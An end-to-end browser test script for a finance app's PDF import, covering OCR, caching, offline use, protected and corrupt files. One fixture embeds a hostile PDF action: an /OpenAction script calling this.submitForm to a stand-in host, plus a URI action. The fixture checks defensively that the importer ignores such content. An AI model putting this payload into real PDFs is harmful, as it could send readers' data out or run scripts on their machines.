/**
 * Full PDF import in a real browser on the production build: pdf.js worker, OCR, caching and offline reuse.
 * Run from the project root: node src/integrations/pdf/e2e/run.mjs
 */
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { rm } from 'node:fs/promises'
import { resolve } from 'node:path'
import { chromium } from 'playwright'
import { build, preview } from 'vite'

const PORT = 5303
const outDir = resolve('node_modules/.ledgerly-pdf-e2e')
const url = `http://localhost:${PORT}/src/integrations/pdf/e2e/harness.html`

await build({
  logLevel: 'error',
  build: { outDir, emptyOutDir: true, rolldownOptions: { input: { index: resolve('index.html'), harness: resolve('src/integrations/pdf/e2e/harness.html') } } },
})
let server = await preview({ logLevel: 'error', build: { outDir }, preview: { port: PORT, strictPort: true } })
const browser = await chromium.launch()
const step = (name, detail = '') => console.log(`ok  ${name}${detail ? `  (${detail})` : ''}`)

const open = async (context) => {
  const page = await context.newPage()
  page.on('pageerror', (e) => problems.push(`page error: ${e.message}`))
  page.on('dialog', (d) => { problems.push(`dialog: ${d.message()}`); void d.dismiss() })
  await page.goto(url)
  await page.waitForFunction(() => 'pdf' in window)
  return page
}
const problems = []
const requests = []
const amounts = (r) => r.batch.transactions.map((t) => [t.date, t.amount])

try {
  // Scans are made in a separate profile so they cannot warm the caches under test.
  const studio = await browser.newContext()
  const maker = await open(studio)
  const scan = (name, dpi, degrees, hidden) => maker.evaluate(async ([n, d, g, h]) => {
    const f = window.pdf.fixtures[n]
    const bytes = await window.pdf.scan(typeof f === 'function' ? f() : f, d, g, h)
    return btoa(Array.from(bytes, (c) => String.fromCharCode(c)).join(''))
  }, [name, dpi, degrees, hidden])
  const scans = { checking: await scan('checking', 200, 0.5), columns: await scan('columns', 300, 0), card: await scan('card', 200, -0.4), brokerage: await scan('brokerage', 200, 0), retirement: await scan('retirement', 150, 0.3) }
  const layered = await scan('card', 100, 0, true)
  await studio.close()

  const context = await browser.newContext()
  context.on('request', (r) => requests.push(r.url()))
  const page = await open(context)
  const text = (p, name) => p.evaluate((n) => { const f = window.pdf.fixtures[n]; return window.pdf.read(window.pdf.fixtures.makePdf(typeof f === 'function' ? f() : f)) }, name)
  const image = (p, data, cancelAt) => p.evaluate(([d, c]) => window.pdf.read(Uint8Array.from(atob(d), (x) => x.charCodeAt(0)), {}, c), [data, cancelAt])
  const vendored = (p) => p.evaluate(async () => {
    const out = {}
    for (const name of await caches.keys()) out[name] = (await (await caches.open(name)).keys()).map((r) => new URL(r.url).pathname)
    return out
  })

  // First visit, no reload: the service worker is still installing when the first PDF is opened.
  const first = await text(page, 'checking')
  assert.equal(first.review?.statements[0].checks.every((c) => c.agrees), true, JSON.stringify(first))
  assert.equal(first.batch.transactions.length, 6)
  step('text statement on the very first visit', `${first.ms} ms`)

  let caches1 = await vendored(page)
  const precache = Object.entries(caches1).filter(([n]) => n.includes('precache')).flatMap(([, v]) => v)
  assert.ok(precache.length > 10)
  assert.equal(precache.filter((p) => p.startsWith('/vendor/') || /pdf\.|tesseract|traineddata/.test(p)).length, 0)
  assert.ok(caches1['ledgerly-document-tools'].some((p) => p.endsWith('pdf.worker.min.mjs')))
  assert.ok(!caches1['ledgerly-document-tools'].some((p) => p.includes('tesseract')))
  step('nothing precached; pdf.js cached on use; OCR not fetched for a text file')

  for (const name of ['columns', 'card', 'brokerage', 'retirement', 'british', 'combined', 'cardVariant', 'european', 'planDetail']) {
    const r = await text(page, name)
    assert.equal(r.review?.statements.every((s) => s.checks.length && s.checks.every((c) => c.agrees)), true, name)
  }
  step('nine more text layouts in the real worker')

  const checkScan = async (p, name) => {
    const expected = await text(p, name)
    const r = await image(p, scans[name])
    if (r.error) throw new Error(`${name}: ${r.error}`)
    assert.deepEqual(amounts(r), amounts(expected), `${name}: ${JSON.stringify(r.batch.errors)} ${JSON.stringify(r.review.pages.map((x) => x.unread))}`)
    const items = r.review.pages.flatMap((x) => x.items)
    assert.ok(items.length && items.every((i) => i.ocr && i.confidence <= 0.7 && i.text.length > 0))
    assert.ok(r.review.pages.every((x) => x.source === 'ocr'))
    // The recognised line sits where the printed line is.
    const [a, b] = [expected, r].map((x) => x.review.pages[0].items.find((i) => i.kind === 'transactions' || i.kind === 'activities').boxes[0])
    assert.ok(Math.abs(a.y - b.y) < 8 && Math.abs(a.x - b.x) < 8, JSON.stringify([a, b]))
    return r
  }
  for (const name of Object.keys(scans)) {
    const r = await checkScan(page, name)
    step(`scanned ${name}`, `${r.ms} ms, OCR confidence ${r.review.pages.map((x) => x.ocrConfidence.toFixed(2)).join(', ')}, balances ${r.review.statements[0].checks.every((c) => c.agrees) ? 'agree' : 'disagree'}`)
  }

  const over = await image(page, layered)
  assert.equal(over.review.pages[0].source, 'text-over-scan')
  assert.ok(over.batch.transactions.length === 4 && over.batch.transactions.every((t) => t.confidence <= 0.7))
  step('a hidden text layer over a scan is read but not trusted as text')

  assert.equal((await image(page, scans.checking, 'recognising')).error, 'cancelled')
  step('cancelled during OCR')

  const analysis = await page.evaluate(async () => {
    const made = () => window.pdf.fixtures.makePdf(window.pdf.fixtures.card)
    return [(await window.pdf.read(made(), {}, 'analysing')).error, (await window.pdf.read(made(), { limits: { analyseMs: 0 } })).error, (await window.pdf.read(made())).batch.transactions.length]
  })
  assert.deepEqual(analysis, ['cancelled', 'timeout', 4])
  step('the analysis worker stops when cancelled or late')

  const md5 = (hex) => createHash('md5').update(Buffer.from(hex, 'hex')).digest('hex')
  await page.exposeFunction('md5hex', md5)
  const locked = await page.evaluate(async () => {
    // makeProtectedPdf wants a synchronous MD5, so hashes are collected first and replayed.
    const known = new Map()
    const hex = (b) => [...b].map((x) => x.toString(16).padStart(2, '0')).join('')
    for (;;) {
      let missing = null
      try {
        const bytes = window.pdf.fixtures.makeProtectedPdf(window.pdf.fixtures.card, 'opensesame', (b) => {
          const h = known.get(hex(b))
          if (!h) { missing = hex(b); throw new Error('missing') }
          return h
        })
        const out = []
        for (const password of [undefined, 'wrong', 'opensesame']) { const r = await window.pdf.read(bytes, { password }); out.push(r.error ?? r.batch.transactions.length) }
        return out
      } catch (e) {
        if (!missing) throw e
        known.set(missing, Uint8Array.from((await window.md5hex(missing)).match(/../g), (x) => parseInt(x, 16)))
      }
    }
  })
  assert.deepEqual(locked, ['password-required', 'password-incorrect', 4])
  const broken = await page.evaluate(async () => {
    const good = window.pdf.fixtures.makePdf(window.pdf.fixtures.card)
    const junk = good.slice()
    for (let i = 60; i < junk.length; i++) junk[i] = (i * 31) & 255
    const active = window.pdf.fixtures.makePdf(window.pdf.fixtures.card,
      '/OpenAction << /S /JavaScript /JS (app.alert\\("run"\\); this.submitForm\\("https://example.invalid/x"\\);) >> /AA << /WC << /S /URI /URI (https://example.invalid/y) >> >>')
    return [(await window.pdf.read(junk)).error, (await window.pdf.read(active)).batch.transactions.length]
  })
  assert.deepEqual(broken, ['corrupt', 4])
  step('password, corrupt and scripted files')

  await page.waitForFunction(async () => (await (await caches.open('ledgerly-document-tools')).keys()).some((r) => r.url.endsWith('openjpeg.wasm')))
  await page.close()

  await server.close()
  await assert.rejects(fetch(`http://localhost:${PORT}/`))
  const offline = await open(context)
  assert.equal((await text(offline, 'card')).batch.transactions.length, 4)
  const again = await checkScan(offline, 'card')
  step('server stopped: text and OCR both work from cache', `${again.ms} ms`)
  server = undefined

  assert.deepEqual(requests.filter((r) => !r.startsWith(`http://localhost:${PORT}/`) && !r.startsWith('blob:') && !r.startsWith('data:')), [])
  step('every request stayed on our own origin', `${requests.length} requests`)
  await context.close()

  server = await preview({ logLevel: 'error', build: { outDir }, preview: { port: PORT, strictPort: true } })
  const bare = await browser.newContext({ serviceWorkers: 'block' })
  const cut = await open(bare)
  await cut.route('**/vendor/tesseract*/**', (r) => r.abort())
  assert.equal((await image(cut, scans.card)).error, 'tools-unavailable')
  await cut.route('**/vendor/**', (r) => r.abort())
  await cut.reload()
  assert.equal((await text(cut, 'card')).error, 'tools-unavailable')
  step('missing tools give a clear error instead of hanging')
  assert.deepEqual(problems, [])
} finally {
  await browser.close()
  await server?.close()
  await rm(outDir, { recursive: true, force: true })
}
